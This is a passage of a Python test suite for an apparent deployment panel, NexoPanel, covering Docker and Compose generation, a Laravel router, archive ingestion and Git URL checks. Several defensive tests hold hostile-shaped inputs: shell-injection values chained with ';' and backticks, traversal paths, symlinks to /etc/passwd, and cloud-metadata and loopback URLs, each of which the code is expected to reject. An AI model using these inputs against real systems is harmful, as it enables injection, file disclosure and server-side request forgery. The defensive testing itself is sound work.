        "`touch /tmp/nexopanel-injected`",
        "python -c 'print(1)'",
    ):
        with pytest.raises(ValueError):
            validate_command(command)
    with pytest.raises(ValueError):
        validate_document_root("../public")
    with pytest.raises(ValueError):
        validate_document_root("/var/www")

    first = {"b": 2, "a": {"z": 1, "y": 2}}
    second = {"a": {"y": 2, "z": 1}, "b": 2}
    assert canonical_plan_hash(first) == canonical_plan_hash(second)
    assert len(canonical_plan_hash(first)) == 64


def test_plan_rejects_absolute_document_root() -> None:
    plan = _valid_laravel_rust_plan()
    plan["document_root"] = "/var/www"

    with pytest.raises(ValidationError, match="relative"):
        DeploymentPlan.model_validate(plan)


def test_source_manifests_cannot_inject_deployment_commands(tmp_path: Path) -> None:
    payload = "node server.js; touch /tmp/nexopanel-injected"
    _write_json(
        tmp_path / "package.json",
        {"scripts": {"build": payload, "start": payload}},
    )

    plan = scan_source(tmp_path)["plan"]

    assert plan["build_command"] == "npm run build"
    assert plan["start_command"] == "npm run start"
    assert payload not in json.dumps(plan)


def test_source_binary_name_cannot_inject_deploy_command(tmp_path: Path) -> None:
    marker = tmp_path / "injected"
    (tmp_path / "Cargo.toml").write_text(
        f"""[package]
name = "worker"
version = "0.1.0"
edition = "2021"
default-run = "worker; touch {marker}"
""",
        encoding="utf-8",
    )

    with pytest.raises(ValueError, match="valid binary name"):
        scan_source(tmp_path)
    assert not marker.exists()


def test_laravel_rust_plan_pins_the_port_and_health_path() -> None:
    raw_plan = _valid_laravel_rust_plan()

    DeploymentPlan.model_validate(raw_plan)

    wrong_port = json.loads(json.dumps(raw_plan))
    wrong_port["container_port"] = 8080
    with pytest.raises(ValidationError, match="container port 3000"):
        DeploymentPlan.model_validate(wrong_port)

    wrong_path = json.loads(json.dumps(raw_plan))
    wrong_path["health_check_path"] = "/health"
    with pytest.raises(ValidationError, match="/up health check path"):
        DeploymentPlan.model_validate(wrong_path)


def test_laravel_rust_database_url_selects_the_mariadb_dialect() -> None:
    """Laravel Rust picks its dialect from the DATABASE_URL scheme.

    MySQL and MariaDB share a SQLx driver but not every statement, so the
    managed MariaDB server must be addressed with ``mariadb://``. The
    framework also reads ``DB_CONNECTION`` as the *name* of a connection
    rather than as a driver name, so NexoPanel must not inject one.
    """
    environment, url = _managed_database_environment(
        runtime="laravel-rust",
        engine="mariadb",
        db_host="host.docker.internal",
        db_port=3306,
        db_name="np_app_1",
        db_user="u_app_1",
        db_password="p@ss word",
    )
    assert url == (
        "mariadb://u_app_1:p%40ss%20word@host.docker.internal:3306/np_app_1"
    )
    assert "DB_CONNECTION" not in environment
    assert environment["DB_HOST"] == "host.docker.internal"
    assert environment["DB_PORT"] == "3306"
    assert environment["DB_NAME"] == "np_app_1"
    assert environment["DB_DATABASE"] == "np_app_1"
    assert environment["DB_USER"] == "u_app_1"
    assert environment["DB_USERNAME"] == "u_app_1"

    environment, url = _managed_database_environment(
        runtime="laravel-rust",
        engine="postgresql",
        db_host="host.docker.internal",
        db_port=5432,
        db_name="np_app_1",
        db_user="u_app_1",
        db_password="secret",
    )
    assert url == (
        "postgresql://u_app_1:secret@host.docker.internal:5432/np_app_1"
    )
    assert "DB_CONNECTION" not in environment

    # Other runtimes keep the conventional MySQL scheme and driver name.
    environment, url = _managed_database_environment(
        runtime="php",
        engine="mariadb",
        db_host="host.docker.internal",
        db_port=3306,
        db_name="np_app_1",
        db_user="u_app_1",
        db_password="secret",
    )
    assert url.startswith("mysql://")
    assert environment["DB_CONNECTION"] == "mariadb"


def test_rust_deploy_commands_compose_and_dockerfile_are_safe() -> None:
    plan = DeploymentPlan.model_validate(_valid_laravel_rust_plan())

    dockerfile = _dockerfile(plan)
    compose = _compose_document(
        plan,
        deployment_id=41,
        job_id=7,
        domain="rust.example.com",
        host_port=18_123,
        secret_names=plan.secret_names,
        environment={"DB_HOST": "host.docker.internal"},
    )
    app = compose["services"]["app"]

    assert 'RUN ["npm","ci","--audit=false","--fund=false"]' in dockerfile
    assert 'RUN ["npm","run","build"]' in dockerfile
    assert 'CMD ["/app/bin/laravel-app"]' in dockerfile
    assert "USER app" in dockerfile
    assert app["command"] == [
        "/app/nexopanel-entrypoint.sh",
        "/app/bin/laravel-app",
    ]
    assert app["user"] == "app:app"
    assert app["read_only"] is True
    assert app["cap_drop"] == ["ALL"]
    assert app["ports"] == ["127.0.0.1:18123:3000"]
    assert app["secrets"] == ["APP_KEY", "DATABASE_URL", "DB_PASSWORD"]
    assert compose["secrets"] == {
        "APP_KEY": {"file": "./secrets/APP_KEY"},
        "DATABASE_URL": {"file": "./secrets/DATABASE_URL"},
        "DB_PASSWORD": {"file": "./secrets/DB_PASSWORD"},
    }
    assert "APP_KEY" not in app["environment"]
    assert "DATABASE_URL" not in app["environment"]

    entrypoint = _entrypoint(plan.secret_names)
    assert 'export APP_KEY="$(cat "/run/secrets/APP_KEY")"' in entrypoint
    assert 'exec "$@"' in entrypoint


def _valid_laravel_plan() -> dict:
    return {
        "runtime": "laravel",
        "runtime_version": "8.4.28",
        "document_root": "public",
        "build_command": (
            "composer install --no-dev --no-interaction --prefer-dist "
            "--optimize-autoloader"
        ),
        "build_commands": [],
        "frontend_build_commands": [
            "npm ci --audit=false --fund=false",
            "npm run build",
        ],
        "deploy_commands": [],
        "start_command": (
            "php -S 0.0.0.0:8000 -t public /app/nexopanel-router.php"
        ),
        "binary_name": "",
        "cargo_features": [],
        "node_version": "22.23.5",
        "secret_names": ["APP_KEY"],
        "container_port": 8000,
        "health_check_path": "/",
        "database": {"enabled": True, "engine": "mariadb"},
        "mail": {"enabled": False, "mode": "local", "host": "", "port": 25, "username": ""},
        "environment": {
            "LOG_CHANNEL": "stderr",
            "LOG_LEVEL": "info",
            "CACHE_STORE": "file",
            "SESSION_DRIVER": "file",
            "QUEUE_CONNECTION": "sync",
        },
        "enable_tls": False,
        "force_https": False,
        "create_dns_record": False,
    }


def test_the_laravel_runtime_builds_the_frontend_assets_of_the_framework() -> None:
    plan = DeploymentPlan.model_validate(_valid_laravel_plan())

    dockerfile = _dockerfile(plan)
    compose = _compose_document(
        plan,
        deployment_id=42,
        job_id=8,
        domain="app.example.com",
        host_port=18_124,
        secret_names=plan.secret_names,
        environment={**plan.environment, "DB_HOST": "host.docker.internal"},
    )
    app = compose["services"]["app"]

    # The frontend assets are built by a separate Node.js stage.
    assert "FROM node:22.23.5-alpine AS frontend" in dockerfile
    assert 'RUN ["npm","ci","--audit=false","--fund=false"]' in dockerfile
    assert 'RUN ["npm","run","build"]' in dockerfile
    assert "COPY --from=frontend --chown=www-data:www-data /app /app" in dockerfile
    # The application itself runs on PHP.
    assert "FROM php:8.4.28-cli-alpine" in dockerfile
    assert "USER www-data" in dockerfile
    assert "docker-php-ext-install" in dockerfile
    assert "pdo_mysql" in dockerfile
    # The reviewed build command is the composer install of the release.
    assert 'RUN ["composer","install","--no-dev","--no-interaction","--prefer-dist","--optimize-autoloader"]' in dockerfile
    # The front controller of the framework answers the requests.
    assert (
        'CMD ["php","-S","0.0.0.0:8000","-t","public","/app/nexopanel-router.php"]'
        in dockerfile
    )
    assert app["command"] == [
        "/app/nexopanel-entrypoint.sh",
        "php",
        "-S",
        "0.0.0.0:8000",
        "-t",
        "public",
        "/app/nexopanel-router.php",
    ]
    assert app["user"] == "www-data:www-data"
    assert app["read_only"] is True
    assert app["ports"] == ["127.0.0.1:18124:8000"]
    # The writable directories of the framework are a named volume.
    assert "app_storage:/app/storage" in app["volumes"]
    assert app["environment"]["APP_DEBUG"] == "false"
    assert app["environment"]["LOG_CHANNEL"] == "stderr"
    assert app["environment"]["CACHE_STORE"] == "file"
    assert "APP_KEY" not in app["environment"]

    entrypoint = _entrypoint(plan.secret_names, plan.runtime)
    assert 'export APP_KEY="$(cat "/run/secrets/APP_KEY")"' in entrypoint
    assert "mkdir -p /app/storage/app/public" in entrypoint


def test_the_laravel_runtime_runs_the_migrations_of_the_release() -> None:
    plan = DeploymentPlan.model_validate(_valid_laravel_plan())

    commands = _laravel_deploy_commands(plan)

    assert commands == ["php artisan migrate --force"]


def test_the_laravel_router_serves_the_files_of_the_document_root(
    tmp_path: Path,
) -> None:
    router = tmp_path / "nexopanel-router.php"
    router.write_text(_laravel_router(), encoding="utf-8")

    # A static file of the document root is served by the server itself.
    document_root = tmp_path / "public"
    document_root.mkdir()
    (document_root / "index.php").write_text("<?php echo 'front controller';", encoding="utf-8")
    (document_root / "robots.txt").write_text("User-agent: *\n", encoding="utf-8")

    script = (
        "$_SERVER['DOCUMENT_ROOT'] = %s;"
        "$_SERVER['REQUEST_URI'] = '/robots.txt';"
        "$result = require %s;"
        "var_export($result);"
    ) % (
        json.dumps(str(document_root)),
        json.dumps(str(router)),
    )

    completed = subprocess.run(
        ["php", "-r", script],
        capture_output=True,
        text=True,
        timeout=60,
    )

    if completed.returncode != 0:
        pytest.skip(f"php is not available: {completed.stderr.strip()}")
    # ``false`` tells the built-in server to serve the file itself.
    assert completed.stdout.strip() == "false"

    script = (
        "$_SERVER['DOCUMENT_ROOT'] = %s;"
        "$_SERVER['REQUEST_URI'] = '/attendance';"
        "$result = require %s;"
        "var_export($result);"
    ) % (
        json.dumps(str(document_root)),
        json.dumps(str(router)),
    )

    completed = subprocess.run(
        ["php", "-r", script],
        capture_output=True,
        text=True,
        timeout=60,
    )

    if completed.returncode != 0:
        pytest.skip(f"php is not available: {completed.stderr.strip()}")
    # Every other request is answered by the front controller of the framework.
    assert "front controller" in completed.stdout


def test_the_laravel_router_never_leaves_the_document_root(tmp_path: Path) -> None:
    router = tmp_path / "nexopanel-router.php"
    router.write_text(_laravel_router(), encoding="utf-8")

    document_root = tmp_path / "public"
    document_root.mkdir()
    (document_root / "index.php").write_text("<?php echo 'front controller';", encoding="utf-8")
    secret = tmp_path / "secret.txt"
    secret.write_text("secret", encoding="utf-8")

    script = (
        "$_SERVER['DOCUMENT_ROOT'] = %s;"
        "$_SERVER['REQUEST_URI'] = '/../secret.txt';"
        "$result = require %s;"
        "var_export($result);"
    ) % (
        json.dumps(str(document_root)),
        json.dumps(str(router)),
    )

    completed = subprocess.run(
        ["php", "-r", script],
        capture_output=True,
        text=True,
        timeout=60,
    )

    if completed.returncode != 0:
        pytest.skip(f"php is not available: {completed.stderr.strip()}")
    # The file outside of the document root is never served.
    assert "secret" not in completed.stdout
    assert "front controller" in completed.stdout


def test_the_laravel_runtime_keeps_the_published_port_and_document_root() -> None:
    raw_plan = _valid_laravel_plan()
    raw_plan["container_port"] = 9123
    raw_plan["document_root"] = "public"
    raw_plan["start_command"] = "php -S 0.0.0.0:8000 -t public"

    command = _runtime_command(DeploymentPlan.model_validate(raw_plan))

    assert command == [
        "php",
        "-S",
        "0.0.0.0:9123",
        "-t",
        "public",
        "/app/nexopanel-router.php",
    ]


def test_rust_dockerfile_uses_conditional_frontend_stage() -> None:
    raw_plan = _valid_laravel_rust_plan()
    raw_plan.update(
        {
            "runtime": "rust",
            "runtime_version": "1.85.0",
            "frontend_build_commands": [],
            "deploy_commands": [],
            "start_command": "/app/bin/worker",
            "binary_name": "worker",
            "cargo_features": [],
            "node_version": "",
            "secret_names": [],
            "database": {"enabled": False, "engine": "mariadb"},
            "health_check_path": "/",
        }
    )
    plan = DeploymentPlan.model_validate(raw_plan)

    without_frontend = _dockerfile(plan)
    assert " AS frontend" not in without_frontend
    assert '["cargo","build","--release"]' in without_frontend

    frontend_raw = plan.model_dump(mode="json")
    frontend_raw["frontend_build_commands"] = [
        "npm ci --audit=false --fund=false",
        "npm run build",
    ]
    frontend_raw["node_version"] = "22.18.0"
    with_frontend = _dockerfile(DeploymentPlan.model_validate(frontend_raw))
    assert " AS frontend" in with_frontend
    assert "COPY --from=frontend --chown=app:app /app /app" in with_frontend
    # The build user owns the work directory, otherwise it cannot create
    # the node_modules directory of the project.
    assert "RUN chown node:node /app\nUSER node" in with_frontend


def test_the_rust_build_bounds_the_number_of_compiler_processes(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A build must not take the memory of the whole node."""
    raw_plan = _valid_laravel_rust_plan()
    raw_plan.update(
        {
            "runtime": "rust",
            "runtime_version": "1.85.0",
            "frontend_build_commands": [],
            "deploy_commands": [],
            "start_command": "/app/bin/worker",
            "binary_name": "worker",
            "cargo_features": [],
            "node_version": "",
            "secret_names": [],
            "database": {"enabled": False, "engine": "mariadb"},
            "health_check_path": "/",
        }
    )
    plan = DeploymentPlan.model_validate(raw_plan)

    monkeypatch.setattr(settings, "DEPLOYMENT_BUILD_JOBS", 2)
    assert "CARGO_BUILD_JOBS=2" in _dockerfile(plan)

    # A setting of zero or a negative number would stop the build, so at
    # least one compiler process is always allowed.
    monkeypatch.setattr(settings, "DEPLOYMENT_BUILD_JOBS", 0)
    assert "CARGO_BUILD_JOBS=1" in _dockerfile(plan)


def test_the_generated_images_give_the_work_directory_to_the_build_user() -> None:
    """A build user that does not own the work directory cannot install."""
    raw_plan = _valid_laravel_rust_plan()
    raw_plan.update(
        {
            "runtime": "nodejs",
            "runtime_version": "22.18.0",
            "frontend_build_commands": [],
            "deploy_commands": [],
            "start_command": "npm run start",
            "binary_name": "",
            "cargo_features": [],
            "node_version": "",
            "secret_names": [],
            "database": {"enabled": False, "engine": "mariadb"},
            "health_check_path": "/",
            "build_command": "npm run build",
        }
    )
    node_image = _dockerfile(DeploymentPlan.model_validate(raw_plan))
    assert "chown node:node /app /app/data" in node_image

    raw_plan["runtime"] = "python"
    raw_plan["runtime_version"] = "3.13"
    raw_plan["build_command"] = "pip install --no-cache-dir gunicorn"
    python_image = _dockerfile(DeploymentPlan.model_validate(raw_plan))
    assert "chown app:app /app /app/data" in python_image

    raw_plan["runtime"] = "php"
    raw_plan["runtime_version"] = "8.3"
    raw_plan["build_command"] = "php -l index.php"
    raw_plan["document_root"] = "public"
    php_image = _dockerfile(DeploymentPlan.model_validate(raw_plan))
    assert "chown www-data:www-data /app /app/data" in php_image


def test_compose_environment_escapes_dollar_interpolation() -> None:
    raw_plan = _valid_laravel_rust_plan()
    plan = DeploymentPlan.model_validate(raw_plan)

    compose = _compose_document(
        plan,
        deployment_id=42,
        job_id=8,
        domain="rust.example.com",
        host_port=18_124,
        secret_names=plan.secret_names,
        environment={"LITERAL_VALUE": "price=$5 home=${HOME}"},
    )
    app = compose["services"]["app"]

    assert app["environment"]["LITERAL_VALUE"] == "price=$$5 home=$${HOME}"
    assert app["environment"]["APP_ENV"] == "production"
    assert app["environment"]["APP_DEBUG"] == "false"
    assert app["environment"]["PORT"] == "3000"
    assert app["environment"]["SERVER_PORT"] == "3000"
    assert app["environment"]["SERVER_HOST"] == "0.0.0.0"


def test_generic_rust_compose_uses_cloud_port_contract() -> None:
    raw_plan = _valid_laravel_rust_plan()
    raw_plan.update(
        {
            "runtime": "rust",
            "runtime_version": "1.85.0",
            "frontend_build_commands": [],
            "deploy_commands": [],
            "start_command": "/app/bin/worker",
            "binary_name": "worker",
            "cargo_features": [],
            "node_version": "",
            "secret_names": [],
            "database": {"enabled": False, "engine": "mariadb"},
            "health_check_path": "/",
        }
    )
    plan = DeploymentPlan.model_validate(raw_plan)

    compose = _compose_document(
        plan,
        deployment_id=43,
        job_id=9,
        domain="worker.example.com",
        host_port=18_125,
        secret_names=[],
    )
    environment = compose["services"]["app"]["environment"]

    assert environment["PORT"] == "3000"
    assert environment["HOST"] == "::"
    assert "SERVER_PORT" not in environment
    assert "SERVER_HOST" not in environment


def test_effective_compose_policy_accepts_structured_loopback_port() -> None:
    document = {
        "services": {
            "app": {
                "read_only": True,
                "cap_drop": ["ALL"],
                "security_opt": ["no-new-privileges:true"],
                "user": "app:app",
                "environment": {"HOST": "::", "PORT": "3000"},
                "pids_limit": 256,
                "mem_limit": "536870912",
                "cpus": 1.0,
                "ports": [
                    {
                        "mode": "ingress",
                        "target": 3000,
                        "published": "18123",
                        "protocol": "tcp",
                        "host_ip": "127.0.0.1",
                    }
                ],
                "volumes": [
                    {
                        "type": "volume",
                        "source": "np_dep_1_data",
                        "target": "/app/data",
                    }
                ],
                "extra_hosts": {
                    "host.docker.internal": "host-gateway"
                },
            }
        }
    }

    _validate_effective_compose_policy(
        document,
        expected_container_port=3000,
    )

    document["services"]["app"]["ports"][0]["host_ip"] = "0.0.0.0"
    with pytest.raises(DeploymentOrchestrationError, match="non-loopback"):
        _validate_effective_compose_policy(document)

    document["services"]["app"]["ports"][0]["host_ip"] = "127.0.0.1"
    document["services"]["app"]["read_only"] = False
    with pytest.raises(DeploymentOrchestrationError, match="read-only"):
        _validate_effective_compose_policy(document)


def test_effective_compose_policy_accepts_the_managed_host_mapping(
) -> None:
    """Compose rewrites the managed mapping, and every shape is the same."""
    document = {
        "services": {
            "app": {
                "read_only": True,
                "cap_drop": ["ALL"],
                "security_opt": ["no-new-privileges:true"],
                "user": "app:app",
                "environment": {"HOST": "::", "PORT": "3000"},
                "pids_limit": 256,
                "mem_limit": "536870912",
                "cpus": 1.0,
                "ports": ["127.0.0.1:18123:3000"],
                "volumes": [
                    {
                        "type": "volume",
                        "source": "np_dep_1_data",
                        "target": "/app/data",
                    }
                ],
            }
        }
    }

    # A newer Compose writes the mapping with an equals sign, an older one
    # with a colon and the map form is written by the configuration of the
    # operator.
    for extra_hosts in (
        ["host.docker.internal=host-gateway"],
        ["host.docker.internal:host-gateway"],
        {"host.docker.internal": "host-gateway"},
        [{"host": "host.docker.internal", "ip": "host-gateway"}],
    ):
        document["services"]["app"]["extra_hosts"] = extra_hosts
        _validate_effective_compose_policy(document)

    # Any other mapping is refused.
    for extra_hosts in (
        ["host.docker.internal=127.0.0.1"],
        ["other.host:host-gateway"],
        ["host.docker.internal=host-gateway", "other.host:host-gateway"],
        {"host.docker.internal": "192.0.2.10"},
    ):
        document["services"]["app"]["extra_hosts"] = extra_hosts
        with pytest.raises(DeploymentOrchestrationError, match="host mapping"):
            _validate_effective_compose_policy(document)


def test_effective_compose_policy_accepts_the_named_volume_shapes() -> None:
    """Compose reports a named volume with its key or with its name."""
    document = {
        "services": {
            "app": {
                "read_only": True,
                "cap_drop": ["ALL"],
                "security_opt": ["no-new-privileges:true"],
                "user": "app:app",
                "environment": {"HOST": "::", "PORT": "3000"},
                "pids_limit": 256,
                "mem_limit": "536870912",
                "cpus": 1.0,
                "ports": ["127.0.0.1:18123:3000"],
                "volumes": [
                    {
                        "type": "volume",
                        "source": "app_data",
                        "target": "/app/data",
                        "volume": {},
                    }
                ],
            }
        },
        "volumes": {"app_data": {"name": "np_dep_1_data"}},
    }

    # The logical key of the mount and the resolved name of the volume are
    # both accepted.
    _validate_effective_compose_policy(document)

    document["services"]["app"]["volumes"][0]["source"] = "np_dep_1_data"
    _validate_effective_compose_policy(document)

    # A volume of another project is not.
    document["services"]["app"]["volumes"][0]["source"] = "app_data"
    document["volumes"] = {"app_data": {"name": "foreign_volume"}}
    with pytest.raises(DeploymentOrchestrationError, match="host mount"):
        _validate_effective_compose_policy(document)


def test_a_stopped_docker_engine_is_reported_with_the_recovery_step() -> None:
    message = _describe_engine_failure(
        "Cannot connect to the Docker daemon at unix:///run/user/999/docker.sock. "
        "Is the docker daemon running?"
    )
    assert "rootless Docker engine" in message
    assert "systemctl --user start docker.service" in message

    # Every other failure keeps the message of the engine.
    assert _describe_engine_failure("permission denied") == "permission denied"
    assert _describe_engine_failure("") == "Unable to query the Docker engine"


def test_effective_compose_policy_requires_the_approved_container_port() -> None:
    document = {
        "services": {
            "app": {
                "read_only": True,
                "cap_drop": ["ALL"],
                "security_opt": ["no-new-privileges:true"],
                "user": "app:app",
                "environment": {"HOST": "::", "PORT": "3000"},
                "pids_limit": 256,
                "mem_limit": "536870912",
                "cpus": 1.0,
                "ports": ["127.0.0.1:18123:3000"],
                "volumes": [
                    {
                        "type": "volume",
                        "source": "np_dep_1_data",
                        "target": "/app/data",
                    }
                ],
            }
        }
    }

    _validate_effective_compose_policy(
        document,
        expected_container_port=3000,
    )

    document["services"]["app"]["ports"] = ["127.0.0.1:18123:8080"]
    with pytest.raises(DeploymentOrchestrationError, match="container port"):
        _validate_effective_compose_policy(
            document,
            expected_container_port=3000,
        )

    document["services"]["app"]["ports"] = ["127.0.0.1:18123"]
    with pytest.raises(DeploymentOrchestrationError, match="container port"):
        _validate_effective_compose_policy(
            document,
            expected_container_port=3000,
        )

    document["services"]["app"]["ports"] = ["0.0.0.0:18123:3000"]
    with pytest.raises(DeploymentOrchestrationError, match="non-loopback"):
        _validate_effective_compose_policy(
            document,
            expected_container_port=3000,
        )


def test_effective_compose_policy_rejects_secret_path_outside_release(
    tmp_path: Path,
) -> None:
    secret_directory = tmp_path / "secrets"
    secret_directory.mkdir()
    secret_file = secret_directory / "APP_KEY"
    secret_file.write_text("encrypted-at-rest-placeholder", encoding="utf-8")
    document = {
        "services": {
            "app": {
                "read_only": True,
                "cap_drop": ["ALL"],
                "security_opt": ["no-new-privileges:true"],
                "user": "app:app",
                "environment": {"HOST": "::", "PORT": "3000"},
                "pids_limit": 256,
                "mem_limit": "536870912",
                "cpus": 1.0,
                "build": {
                    "context": str(tmp_path / "source"),
                    "dockerfile": "Dockerfile",
                },
                "ports": [
                    {
                        "mode": "ingress",
                        "target": 3000,
                        "published": "18123",
                        "protocol": "tcp",
                        "host_ip": "127.0.0.1",
                    }
                ],
                "volumes": [
                    {
                        "type": "volume",
                        "source": "np_dep_1_data",
                        "target": "/app/data",
                    }
                ],
                "secrets": ["APP_KEY"],
            }
        },
        "secrets": {
            "APP_KEY": {"file": str(secret_file)},
        },
    }

    _validate_effective_compose_policy(
        document,
        expected_secret_names=["APP_KEY"],
        expected_container_port=3000,
        secret_directory=secret_directory,
    )

    # A changed build context could copy unrelated host files into the image
    # that receives the deployment secrets.
    document["services"]["app"]["build"]["context"] = "/"
    with pytest.raises(DeploymentOrchestrationError, match="build context"):
        _validate_effective_compose_policy(
            document,
            expected_secret_names=["APP_KEY"],
            expected_container_port=3000,
            secret_directory=secret_directory,
        )
    document["services"]["app"]["build"]["context"] = str(tmp_path / "source")

    document["secrets"]["APP_KEY"]["file"] = "/etc/passwd"
    with pytest.raises(DeploymentOrchestrationError, match="secret path"):
        _validate_effective_compose_policy(
            document,
            expected_secret_names=["APP_KEY"],
            expected_container_port=3000,
            secret_directory=secret_directory,
        )


def test_laravel_rust_plan_rejects_a_toolchain_older_than_1_99() -> None:
    raw_plan = _valid_laravel_rust_plan()
    raw_plan["runtime_version"] = "1.98.0"

    with pytest.raises(ValidationError, match="1.99 or later"):
        DeploymentPlan.model_validate(raw_plan)


def test_rust_build_command_cannot_change_cargo_feature_resolution() -> None:
    raw_plan = _valid_laravel_rust_plan()
    raw_plan["build_commands"] = ["cargo build --release --features redis"]

    with pytest.raises(ValidationError, match="cargo build --release"):
        DeploymentPlan.model_validate(raw_plan)


def test_deploy_command_rejects_shell_injection() -> None:
    plan = _valid_laravel_rust_plan()
    plan["deploy_commands"] = [
        "/app/bin/laravel-app migrate --force; touch /tmp/nexopanel-injected"
    ]

    with pytest.raises(ValidationError, match="shell operators"):
        DeploymentPlan.model_validate(plan)


def _zip(path: Path, members: list[tuple[str, bytes]]) -> Path:
    with zipfile.ZipFile(path, "w", compression=zipfile.ZIP_DEFLATED) as archive:
        for name, content in members:
            archive.writestr(name, content)
    return path


def test_ingest_archive_rejects_traversal(tmp_path: Path) -> None:
    archive = _zip(tmp_path / "bad.zip", [("../escape.txt", b"bad")])

    with pytest.raises(DeploymentSourceError, match="path traversal"):
        ingest_archive(archive, tmp_path / "output")

    assert not (tmp_path / "escape.txt").exists()


def test_ingest_archive_rejects_drive_style_path(tmp_path: Path) -> None:
    archive = _zip(tmp_path / "drive.zip", [("C:escape.txt", b"bad")])

    with pytest.raises(DeploymentSourceError, match="unsafe path"):
        ingest_archive(archive, tmp_path / "output")


def test_ingest_archive_rejects_zip_symlink(tmp_path: Path) -> None:
    archive_path = tmp_path / "symlink.zip"
    with zipfile.ZipFile(archive_path, "w") as archive:
        info = zipfile.ZipInfo("link")
        info.external_attr = (stat.S_IFLNK | 0o777) << 16
        archive.writestr(info, "/etc/passwd")

    with pytest.raises(DeploymentSourceError, match="link or special file"):
        ingest_archive(archive_path, tmp_path / "output")


def test_ingest_archive_rejects_tar_symlink_and_special_files(tmp_path: Path) -> None:
    for member_type, name in ((tarfile.SYMTYPE, "link"), (tarfile.FIFOTYPE, "pipe")):
        archive_path = tmp_path / f"{name}.tar"
        with tarfile.open(archive_path, "w") as archive:
            info = tarfile.TarInfo(name)
            info.type = member_type
            info.linkname = "/etc/passwd" if member_type == tarfile.SYMTYPE else ""
            archive.addfile(info)
        with pytest.raises(DeploymentSourceError, match="link or special file"):
            ingest_archive(archive_path, tmp_path / f"output-{name}")


def test_ingest_archive_enforces_count_size_and_ratio_limits(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    archive = _zip(tmp_path / "many.zip", [("one", b"12"), ("two", b"34")])
    monkeypatch.setattr(settings, "DEPLOYMENT_ARCHIVE_MAX_FILES", 1)
    with pytest.raises(DeploymentSourceError, match="file count limit"):
        ingest_archive(archive, tmp_path / "count")

    monkeypatch.setattr(settings, "DEPLOYMENT_ARCHIVE_MAX_FILES", 100)
    monkeypatch.setattr(settings, "DEPLOYMENT_ARCHIVE_MAX_FILE_BYTES", 1)
    with pytest.raises(DeploymentSourceError, match="per-file byte limit"):
        ingest_archive(archive, tmp_path / "size")

    monkeypatch.setattr(settings, "DEPLOYMENT_ARCHIVE_MAX_FILE_BYTES", 20_000)
    monkeypatch.setattr(settings, "DEPLOYMENT_ARCHIVE_MAX_RATIO", 1)
    compressed = _zip(tmp_path / "compressed.zip", [("zeros", b"0" * 10_000)])
    with pytest.raises(DeploymentSourceError, match="compression ratio limit"):
        ingest_archive(compressed, tmp_path / "ratio")


def test_ingest_archive_rejects_expanded_and_compressed_limits(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    archive = _zip(tmp_path / "large.zip", [("data", b"x" * 100)])
    monkeypatch.setattr(settings, "DEPLOYMENT_ARCHIVE_MAX_BYTES", 10)
    with pytest.raises(DeploymentSourceError, match="compressed byte limit"):
        ingest_archive(archive, tmp_path / "compressed")

    monkeypatch.setattr(settings, "DEPLOYMENT_ARCHIVE_MAX_BYTES", 10_000)
    monkeypatch.setattr(settings, "DEPLOYMENT_EXTRACTED_MAX_BYTES", 10)
    with pytest.raises(DeploymentSourceError, match="expanded byte limit"):
        ingest_archive(archive, tmp_path / "expanded")


def test_ingest_archive_rejects_malformed_and_duplicate_paths(tmp_path: Path) -> None:
    malformed = tmp_path / "malformed.zip"
    malformed.write_bytes(b"not an archive")
    with pytest.raises(DeploymentSourceError):
        ingest_archive(malformed, tmp_path / "malformed-output")

    duplicate = tmp_path / "duplicate.zip"
    with zipfile.ZipFile(duplicate, "w") as archive:
        archive.writestr("same.txt", b"one")
        archive.writestr("./same.txt", b"two")
    with pytest.raises(DeploymentSourceError, match="duplicate paths"):
        ingest_archive(duplicate, tmp_path / "duplicate-output")


def test_ingest_archive_extracts_regular_files_and_hashes_tree(tmp_path: Path) -> None:
    archive = _zip(tmp_path / "safe.zip", [("app/index.txt", b"hello")])

    result = ingest_archive(archive, tmp_path / "output")

    assert result["format"] == "zip"
    assert result["files"] == 1
    assert (tmp_path / "output" / "app" / "index.txt").read_bytes() == b"hello"
    assert len(result["tree_sha256"]) == 64
    assert detect_archive_format(archive) == "zip"


def test_git_url_validation_rejects_unsafe_urls(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr(socket, "getaddrinfo", _public_dns)
    for url in (
        "file:///tmp/repo",
        "git://example.com/repo.git",
        "http://example.com/repo.git",
        "https://user:secret@example.com/repo.git",
        "https://example.com/repo.git\nnext",
        "ssh://git@example.com/repo.git",
    ):
        with pytest.raises(DeploymentSourceError):
            validate_git_repository_url(url)

    assert validate_git_repository_url("https://example.com/org/repo.git").startswith(
        "https://example.com:"
    )
    assert validate_git_repository_url("git@example.com:org/repo.git") == (
        "git@example.com:org/repo"
    )


def test_git_url_validation_rejects_private_and_loopback_hosts(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setattr(socket, "getaddrinfo", _private_dns)
    with pytest.raises(DeploymentSourceError, match="non-public"):
        validate_git_repository_url("https://private.example/repo.git")
    with pytest.raises(DeploymentSourceError, match="non-public"):
        validate_git_repository_url("https://127.0.0.1/repo.git")
    with pytest.raises(DeploymentSourceError, match="non-public"):
        validate_git_repository_url("https://169.254.169.254/latest/meta-data")


def test_exact_allowed_git_host_can_use_private_address(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setattr(socket, "getaddrinfo", _private_dns)
    monkeypatch.setattr(settings, "DEPLOYMENT_GIT_ALLOWED_HOSTS", ["private.example"])

    assert validate_git_repository_url("https://private.example/repo.git")


def test_git_ref_validation() -> None:
    assert validate_git_ref("feature/test-1") == "feature/test-1"
    for ref in ("../main", "-main", "main;rm", "main..other", "main.lock", "a//b"):
        with pytest.raises(DeploymentSourceError):
            validate_git_ref(ref)


def test_credential_scope_matching_is_exact(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(socket, "getaddrinfo", _public_dns)
    url = "https://example.com/org/repo.git"
    assert credential_scope_matches(url, "https://example.com/org/repo.git")
    assert credential_scope_matches(url, "example.com/org/repo")
    # A path-only scope is ambiguous across Git providers, and a host-only
    # scope would authorize every repository on that host. Neither is an exact
    # repository grant.
    assert not credential_scope_matches(url, "/org/repo")
    assert not credential_scope_matches(url, "example.com")
    assert not credential_scope_matches(url, "https://example.com/org/other.git")
    assert not credential_scope_matches(url, "https://other.example/org/repo.git")
    assert not credential_scope_matches(url, "*.example.com")
    assert not credential_scope_matches(
